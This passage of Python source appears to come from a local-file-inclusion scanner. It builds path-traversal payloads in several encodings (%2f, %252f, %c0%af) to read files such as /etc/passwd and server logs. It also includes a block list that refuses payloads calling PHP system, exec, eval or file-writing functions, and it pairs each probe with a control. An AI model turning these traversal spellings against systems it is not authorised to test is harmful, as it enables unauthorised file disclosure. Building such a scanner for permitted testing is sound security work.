     'this wrapper needs an upload, or writes, or dials out'),
    (re.compile(r'pearcmd(?:\.php)?\b.*config-create', re.I | re.S),
     'the pearcmd config-create gadget writes a file to the target'),
    (re.compile(r'\b(?:system|exec|shell_exec|passthru|popen|proc_open|'
                r'pcntl_exec)\s*\(', re.I),
     'the payload would run an operating system command'),
    (re.compile(r'\b(?:file_put_contents|fwrite|fputs|unlink|rmdir|rename|'
                r'copy|mkdir|chmod|chown|move_uploaded_file)\s*\(', re.I),
     'the payload would write to or delete from the filesystem'),
    (re.compile(r'\b(?:eval|assert|create_function|preg_replace)\s*\(', re.I),
     'the payload would evaluate attacker-supplied code beyond the marker'),
    (re.compile(r'`[^`]+`'), 'the payload contains a shell backtick'),
    (re.compile(r'\$_(?:GET|POST|REQUEST|COOKIE)\s*\[', re.I),
     'the payload would leave a parameter-driven backdoor behind'),
    (re.compile(r'/(?:etc/shadow|etc/sudoers|etc/gshadow)$', re.I), None),
]

# The allowlist for code that is permitted to reach include(): an echo of a
# proof marker, and nothing else.  Whitespace is removed before matching, so
# comments and line breaks cannot pad a second statement past it.
_MARKER_ECHO = re.compile(r"^<\?(?:php\s*echo|=)\s*'?[a-z0-9]{4,40}'?;?\s*\?>$",
                          re.I)
_B64_RUN = re.compile(r'[A-Za-z0-9+/]{12,}={0,2}')
_CODE_TAG = re.compile(r'<\?')
# `data:` and `php://filter/…/resource=data:` both carry their content after
# the first comma.  Pulling it out by structure rather than by run-hunting is
# exact, and a short blob - `<?=`id`?>` is only fifteen base64 characters -
# cannot slip under a minimum run length that way.
_DATA_URI = re.compile(r'data:[^,]{0,80},(.*)$', re.I | re.S)


def _views(text):
    """Every form of a payload the target might actually interpret.

    A guard that inspects only the string it was handed is not a guard.  PHP
    sees a value after the web server has percent-decoded it, and it sees the
    *contents* of a base64 blob after `convert.base64-decode` or a
    `;base64,` data URI has decoded that.  So `data://text/plain;base64,<b64
    of anything>` and `%73ystem` both walk straight through a substring
    check, and both are exactly what this guard exists to stop.

    Base64 runs are only decoded when the payload says it will be decoded -
    it mentions `base64` or a data URI - and only when the result is text.
    That keeps a filter chain's charset names, which are full of long
    alphanumeric tokens, from being decoded into noise and refused for it.
    """
    views = [text]
    for _ in range(2):
        try:
            decoded = unquote(views[-1])
        except Exception:                                   # pragma: no cover
            break
        if decoded == views[-1]:
            break
        views.append(decoded)

    decodable = [view for view in views
                 if 'base64' in view.lower() or 'data:' in view.lower()]
    candidates = []
    for view in decodable:
        match = _DATA_URI.search(view)
        if match:
            candidates.append(match.group(1))
        candidates += _B64_RUN.findall(view)
    for run in candidates:
        decoded = _as_text(run)
        if decoded is not None:
            views.append(decoded)
    return views


def _as_text(run):
    """A base64 candidate decoded, but only when it decodes to text.

    Refusing binary results is what keeps a filter chain's charset names -
    long alphanumeric tokens that are not base64 of anything - from being
    turned into noise and then refused for containing it by accident.
    """
    cleaned = re.sub(r'[^A-Za-z0-9+/=]', '', str(run or ''))
    if len(cleaned) < 8:
        return None
    padded = cleaned.rstrip('=')
    padded += '=' * (-len(padded) % 4)
    try:
        raw = base64.b64decode(padded, validate=False)
    except Exception:
        return None
    if len(raw) < 6:
        return None
    printable = sum(1 for byte in raw
                    if 32 <= byte < 127 or byte in (9, 10, 13))
    if printable / float(len(raw)) < 0.9:
        return None
    return raw.decode('utf-8', 'replace')


def safe(payload, aggressive=False):
    """May this payload be sent?  Returns (True, '') or (False, reason).

    The last check before anything leaves the machine.  It is applied to every
    decoding of the payload the target could perform, not just to the bytes as
    written - see `_views`.
    """
    if payload is None:
        return False, 'there is no payload to check'
    text = str(payload)
    if not text:
        return False, 'there is no payload to check'

    for view in _views(text):
        for pattern, reason in _REFUSED:
            if reason is None:
                continue
            if pattern.search(view):
                if aggressive and 'pearcmd' in reason:
                    continue
                return False, reason
        # The one generated-code exception: the filter chain and the data
        # wrapper both carry PHP, and both are allowed to carry exactly one
        # statement - an echo of a marker.  Anything else in a payload that
        # reaches include() is refused, whatever built it.
        if _CODE_TAG.search(view):
            for block in re.findall(r'<\?.*?(?:\?>|$)', view, re.S):
                stripped = re.sub(r'\s+', '', block)
                if not _MARKER_ECHO.match(stripped):
                    return False, ('the payload would have include() run PHP '
                                   'other than an echo of a proof marker')
    return True, ''


def marker(prefix='fis'):
    """A proof marker: lowercase letters and digits, starting with letters.

    Letters first because a template that casts the value to a number would
    swallow a marker that begins with a digit, and the whole technique rests
    on being able to say "this string was not in the request".
    """
    import random
    body = ''.join(random.choice(string.ascii_lowercase) for _ in range(4))
    tail = ''.join(random.choice(string.ascii_lowercase + string.digits)
                   for _ in range(6))
    return prefix + body + tail


def junk_path(os_family=None):
    """A path shaped exactly like a probe but certain not to exist.

    This is the control for every read technique: the same payload, the same
    encoding, the same depth, pointing at a file that is not there.  A
    response that satisfies a file signature for *this* payload means the
    signature matches something the application prints on its own.
    """
    name = marker('zz')
    if os_family == WINDOWS:
        return 'C:/Windows/%s.ini' % name
    return '/etc/%s' % name


# Every path this tool knows how to ask for, and every spelling a payload
# can carry it in.  Built once: `path_of()` and `control_for()` are each
# called per candidate payload - up to 260 per parameter - and rebuilding
# forty-five paths times six encodings with a regex substitution apiece on
# every call was the most expensive non-network work in a scan.
KNOWN_PATHS = (UNIX_PROBES + WINDOWS_PROBES + LOG_PATHS + UNIX_IMPACT
               + WINDOWS_IMPACT)


def _separator_forms(path):
    """The spellings of one already-name-spelled path, by separator."""
    tail = _strip_root(path)
    return [
        path,
        tail,
        tail.replace('/', '%2f'),
        tail.replace('/', '%252f'),
        tail.replace('/', '\\'),
        tail.replace('/', '%5c'),
        tail.replace('/', '%c0%af'),
    ]


def _forms_of(path):
    """The spellings of `path` a payload may contain, as (form, name_defeat).

    Both halves of the payload's spelling are enumerated - how the separators
    were written *and* how the filename was written - because the engine uses
    this table to recognise which file a payload asked for, and then to build
    the control that asks for a file which cannot exist.  If the name defeat
    were not carried through to the control, the control would be a plainer
    payload than the one it is meant to neutralise: an endpoint that answers
    differently to anything containing a percent sign would pass the control
    and the finding would be false.  The `kind` recorded here is what
    `swap_path` puts back.
    """
    out = [(form, None) for form in _separator_forms(path)]
    for kind in NAME_DEFEAT_NAMES:
        spelled = spell_name(path, kind)
        if spelled == path:
            continue
        out += [(form, kind) for form in _separator_forms(spelled)]
    return out


def _build_path_forms(paths):
    """(form lowercased, canonical path, name defeat), longest form first.

    Longest first so that a payload naming /var/log/apache2/access.log is
    attributed to that and not to /var/log - and so that the `/etc/./passwd`
    spelling is recognised as itself rather than as a bare `passwd` that
    happens to be a substring of it.
    """
    return sorted({(form.lower(), path, kind)
                   for path in paths
                   for form, kind in _forms_of(path) if form},
                  key=lambda item: -len(item[0]))


_PATH_FORMS = _build_path_forms(KNOWN_PATHS)


def register_paths(paths):
    """Teach the lookup table the operator's own `--read` paths.

    Without this the flag is decoration: `path_of()` would not recognise the
    path inside a payload built from it, so `_read` would skip every
    candidate and the file would never be asked for.
    """
    global KNOWN_PATHS, _PATH_FORMS
    added = [str(path) for path in (paths or [])
             if str(path) and str(path) not in KNOWN_PATHS]
    if not added:
        return []
    KNOWN_PATHS = KNOWN_PATHS + added
    _PATH_FORMS = _build_path_forms(KNOWN_PATHS)
    # The table this memo answers from has just been replaced, so every
    # answer in it predates the operator's own paths.  Not clearing it here
    # is the difference between a cache and a bug: a payload built for a
    # `--read` path would be looked up, found to be memoised as "no known
    # path", and skipped - which is exactly the failure `register_paths`
    # exists to prevent.
    _spelling_of.cache_clear()
    return added


def oracle_for(path):
    """The strictest oracle available for a path, or None.

    A per-file signature first, then the format family (access log, error
    log, dotenv, private key, INI).  A path with neither cannot be confirmed
    structurally, so it is not allowed to carry a finding - it is still read
    during the impact pass, where `source_marks` can vouch for it.
    """
    return signature_for(path) or signatures.generic_for(path)


def path_of(payload):
    """Which canonical file a payload is asking for, or ''.

    The longest matching spelling wins: a payload that contains both
    `etc/passwd` and `var/log/apache2/access.log` is asking for the latter.
    """
    found = spelling_of(payload)
    return found[0] if found else ''


@lru_cache(maxsize=1024)
def _spelling_of(text):
    lowered = text.lower()
    for form, path, kind in _PATH_FORMS:
        if form in lowered:
            return path, form, kind
    return None


def spelling_of(payload):
    """(canonical path, matched form, name defeat) for a payload, or None.

    Memoised, because it is asked the same question about the same string
    several times in a row: once to decide whether a candidate is worth
    sending, once to key the strike counter, and once more inside
    `swap_path` when the control is built.  The table it walks grew by a
    factor of four when the name spellings were added to it - every path in
    every separator encoding *and* every name spelling - and this is on the
    path that runs up to 260 times per parameter.

    The keys are payload strings, which are small, so the cache is sized for
    a whole parameter's candidate list rather than kept tiny.
    """
    text = str(payload or '')
    if not text:
        return None
    try:
        return _spelling_of(text)
    except TypeError:                                      # pragma: no cover
        return None


def swap_path(payload, new_path):
    """The same payload asking for a different file, or None.

    Only the filename changes - the depth, the separator style and the
    encoding are kept exactly as they are, because that is what makes the
    second read evidence about the *parameter* rather than about a new
    payload.  Returning None rather than guessing is deliberate: a swap that
    silently changed the encoding as well would be a different question.
    """
    text = str(payload or '')
    found = spelling_of(text)
    if not found:
        return None
    _current, form, kind = found
    start = text.lower().find(form)
    if start < 0:                                          # pragma: no cover
        return None
    # The replacement is spelled the way the original was - same separator
    # encoding, same name defeat - so the control differs from the payload in
    # the filename and in nothing else.
    replacement = _match_encoding(form, spell_name(new_path, kind))
    return text[:start] + replacement + text[start + len(form):]


def respell(payload, kind):
    """The same payload asking for the same file, spelled another way.

    The file does not change, the depth does not change, the separator
    encoding does not change - only how the filename is written.  That is
    what makes it safe to hand to the confirmation gate: the control built
    from the result asks the identical question with an impossible filename.
    Returns None when the payload's path is already spelled that way, or when
    there is no path in it to respell.
    """
    text = str(payload or '')
    found = spelling_of(text)
    if not found:
        return None
    path, form, current = found
    if current == kind:
        return None
    spelled = spell_name(path, kind)
    if spelled == path:
        return None
    start = text.lower().find(form)
    if start < 0:                                          # pragma: no cover
        return None
    replacement = _match_encoding(form, spelled)
    variant = text[:start] + replacement + text[start + len(form):]
    return variant if variant != text else None


def control_for(payload, os_family=None):
    """The neutralised twin of a payload.

    Same length, same encoding, same wrapper - only the filename is replaced
    by one that cannot exist.  Keeping everything else identical is what makes
    the comparison mean something: if the response still looks like a file
    read, the payload was never what produced it.
    """
    return swap_path(payload, junk_path(os_family))


def _match_encoding(sample, path):
    """Encode `path` the way `sample` was encoded."""
    tail = _strip_root(path)
    if '%252f' in sample:
        return tail.replace('/', '%252f')
    if '%2f' in sample.lower():
        return tail.replace('/', '%2f')
    if '%c0%af' in sample.lower():
        return tail.replace('/', '%c0%af')
    if '\\' in sample:
        return tail.replace('/', '\\')
    if sample.startswith('/') or re.match(r'^[A-Za-z]:', sample):
        return path
    return tail


def signature_for(path):
    """The oracle that decides whether a response really carries `path`."""
    normalised = str(path or '').replace('\\', '/')
    for read in signatures.READS:
        if not read.path:
            continue
        if read.path.replace('\\', '/').lower() == normalised.lower():
            return read
    # A tail match covers the same file reached by a different spelling
    # (C:/Windows/win.ini vs c:\windows\win.ini).
    tail = normalised.rsplit('/', 1)[-1].lower()
    for read in signatures.READS:
        if read.path and read.path.replace('\\', '/').rsplit('/', 1)[-1].lower() == tail:
            return read
    return None
